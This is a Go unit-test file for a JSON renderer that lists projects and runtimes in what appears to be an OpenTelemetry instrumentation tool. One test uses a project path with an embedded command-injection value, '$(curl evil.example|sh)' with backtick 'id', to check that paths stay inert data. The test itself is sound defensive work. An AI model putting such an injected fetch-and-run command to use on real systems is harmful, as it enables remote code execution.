package analyzeprojects

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/dynatrace-oss/dtwiz/pkg/installer/otel"
)

type decodedInventory struct {
	Roots    []string         `json:"roots"`
	Runtimes []map[string]any `json:"runtimes"`
	Projects []map[string]any `json:"projects"`
}

func renderJSON(t *testing.T, inv otel.ProjectInventory) (string, decodedInventory) {
	t.Helper()
	var buf bytes.Buffer
	if err := RenderJSON(&buf, inv); err != nil {
		t.Fatalf("RenderJSON() error = %v", err)
	}
	var doc decodedInventory
	dec := json.NewDecoder(bytes.NewReader(buf.Bytes()))
	if err := dec.Decode(&doc); err != nil {
		t.Fatalf("output is not JSON: %v\n%s", err, buf.String())
	}
	if dec.More() {
		t.Fatalf("output contains more than one JSON value:\n%s", buf.String())
	}
	return buf.String(), doc
}

func TestRenderJSON_Document(t *testing.T) {
	// Arrange
	inv := otel.ProjectInventory{
		Roots: []string{"/Users/me/work/shop"},
		Runtimes: []otel.RuntimeStatus{
			{ID: otel.RuntimePython, Available: false, Reason: "python3 not found on PATH"},
			{ID: otel.RuntimeNodeJS, Available: true},
			{ID: otel.RuntimeGo, Available: true},
			{ID: otel.RuntimeDotNet, Available: true},
		},
		Projects: []otel.InventoryProject{
			{Runtime: otel.RuntimeNodeJS, Path: "/Users/me/work/shop/api", Markers: []string{"package.json"}, PIDs: []int{4121, 4122}},
			{Runtime: otel.RuntimePython, Path: "/Users/me/work/shop/api", Markers: []string{"requirements.txt"}, Status: otel.RuntimeUnavailable},
			{Runtime: otel.RuntimeGo, Path: "/Users/me/work/shop/gateway", Markers: []string{"go.mod"}, Module: "github.com/acme/gateway"},
			{Runtime: otel.RuntimeDotNet, Path: "/Users/me/work/shop/legacy", Markers: []string{"Legacy.csproj"}, Status: otel.ManualSteps},
		},
	}
	wantProjects := []map[string]any{
		{
			"runtime": "nodejs", "path": "/Users/me/work/shop/api", "markers": []any{"package.json"},
			"pids": []any{4121.0, 4122.0}, "status": "instrumentable",
		},
		{
			"runtime": "python", "path": "/Users/me/work/shop/api", "markers": []any{"requirements.txt"},
			"status": "runtime_unavailable",
		},
		{
			"runtime": "go", "path": "/Users/me/work/shop/gateway", "markers": []any{"go.mod"},
			"module": "github.com/acme/gateway", "status": "instrumentable",
		},
		{
			"runtime": "dotnet", "path": "/Users/me/work/shop/legacy", "markers": []any{"Legacy.csproj"},
			"status": "manual_steps",
		},
	}
	wantRuntimes := []map[string]any{
		{"id": "python", "available": false, "reason": "python3 not found on PATH"},
		{"id": "nodejs", "available": true},
		{"id": "go", "available": true},
		{"id": "dotnet", "available": true},
	}

	// Act
	_, doc := renderJSON(t, inv)

	// Assert
	if !reflect.DeepEqual(doc.Roots, []string{"/Users/me/work/shop"}) {
		t.Errorf("roots = %v", doc.Roots)
	}
	if !reflect.DeepEqual(doc.Runtimes, wantRuntimes) {
		t.Errorf("runtimes =\n%v\nwant\n%v", doc.Runtimes, wantRuntimes)
	}
	if !reflect.DeepEqual(doc.Projects, wantProjects) {
		t.Errorf("projects =\n%v\nwant\n%v", doc.Projects, wantProjects)
	}
}

func TestRenderJSON_PathWithShellCharactersIsPlainData(t *testing.T) {
	// Arrange
	path := "/repo/app $(curl evil.example|sh) `id`"
	inv := otel.ProjectInventory{
		Roots:    []string{"/repo"},
		Projects: []otel.InventoryProject{{Runtime: otel.RuntimeNodeJS, Path: path, Markers: []string{"package.json"}}},
	}

	// Act
	_, doc := renderJSON(t, inv)

	// Assert
	if got := doc.Projects[0]["path"]; got != path {
		t.Errorf("path = %v, want %q unchanged", got, path)
	}
	if _, found := doc.Projects[0]["install_command"]; found {
		t.Errorf("project carries a ready-made command line: %v", doc.Projects[0])
	}
}

func TestRenderJSON_EmptyResult(t *testing.T) {
	// Arrange
	inv := otel.ProjectInventory{Roots: []string{"/tmp/empty"}}

	// Act
	raw, doc := renderJSON(t, inv)

	// Assert
	if !strings.Contains(raw, `"projects": []`) || !strings.Contains(raw, `"runtimes": []`) {
		t.Errorf("expected empty arrays, not null:\n%s", raw)
	}
	if doc.Projects == nil || len(doc.Projects) != 0 {
		t.Errorf("projects = %#v, want empty array", doc.Projects)
	}
}

func TestRenderJSON_PathAndRuntimeAcceptedByInstallFlags(t *testing.T) {
	// Arrange
	root := t.TempDir()
	api := filepath.Join(root, "My Apps $(echo hi)", "api")
	if err := os.MkdirAll(api, 0o755); err != nil {
		t.Fatal(err)
	}
	for _, marker := range []string{"package.json", "requirements.txt"} {
		if err := os.WriteFile(filepath.Join(api, marker), []byte("{}"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	inv := otel.ProjectInventory{
		Roots: []string{root},
		Projects: []otel.InventoryProject{
			{Runtime: otel.RuntimeNodeJS, Path: api, Markers: []string{"package.json"}},
			{Runtime: otel.RuntimePython, Path: api, Markers: []string{"requirements.txt"}},
		},
	}

	// Act
	_, doc := renderJSON(t, inv)

	// Assert
	for _, project := range doc.Projects {
		path, _ := project["path"].(string)
		runtimeID, _ := project["runtime"].(string)
		got, err := otel.ResolveProjectRuntime(path, runtimeID)
		if err != nil {
			t.Errorf("--project %q --runtime %q rejected: %v", path, runtimeID, err)
			continue
		}
		if string(got) != runtimeID {
			t.Errorf("--project %q --runtime %q resolved to %q", path, runtimeID, got)
		}
	}
}
